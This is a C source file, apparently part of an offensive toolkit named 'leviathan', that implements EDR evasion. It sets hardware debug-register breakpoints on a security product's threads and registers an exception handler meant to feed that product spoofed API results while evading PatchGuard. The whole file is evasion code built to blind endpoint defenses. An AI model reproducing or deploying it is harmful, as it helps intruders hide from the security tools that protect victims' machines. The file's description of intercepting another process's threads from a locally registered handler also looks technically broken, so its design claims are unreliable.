#include "../include/leviathan.h"
/*
 * hw_breakpoint_hook.c — use DR0-DR3 hardware breakpoints on the EDR's
 * own threads. When the EDR calls the hooked NTAPI, control traps to
 * our #DB handler which returns spoofed results. Invisible to PatchGuard
 * (PG does not patrol DR registers on other processes' threads).
 * Replaces SSDT/inline hooks entirely.
 */
static void(*lv_dr_handler)(void*,CONTEXT*)=0;
static LONG CALLBACK lv_seh(EXCEPTION_POINTERS*ep){
 if(ep->ExceptionRecord->ExceptionCode==0x80000003||ep->ExceptionRecord->ExceptionCode==STATUS_SINGLE_STEP){
  /* #BP / #DB trap */
  if(lv_dr_handler)lv_dr_handler((void*)ep->ExceptionRecord->ExceptionAddress,ep->ContextRecord);
  ep->ContextRecord->EFlags|=(1<<16);/* RF — skip re-trap */
  return -1;/* EXCEPTION_CONTINUE_EXECUTION */
 }
 return 0;
}
void lv_stealth5_hw_bp_set(DWORD tid,void*addr,u8 dr_index,void(*handler)(void*,CONTEXT*)){
 if(dr_index>3)return;
 HANDLE t=OpenThread(0x1FFFFF,0,tid);/* THREAD_ALL_ACCESS */
 if(!t)return;
 lv_dr_handler=handler;
 AddVectoredExceptionHandler(1,(PVECTORED_EXCEPTION_HANDLER)lv_seh);
 CONTEXT ctx;ctx.ContextFlags=0x10010;/* CONTROL | DEBUG_REGISTERS */
 GetThreadContext(t,&ctx);
 (&ctx.Dr0)[dr_index]=(DWORD_PTR)addr;
 ctx.Dr7=(ctx.Dr7&~(3<<(dr_index*2)))|(1<<(dr_index*2));/* enable local bp, execute */
 SetThreadContext(t,&ctx);
 CloseHandle(t);
}
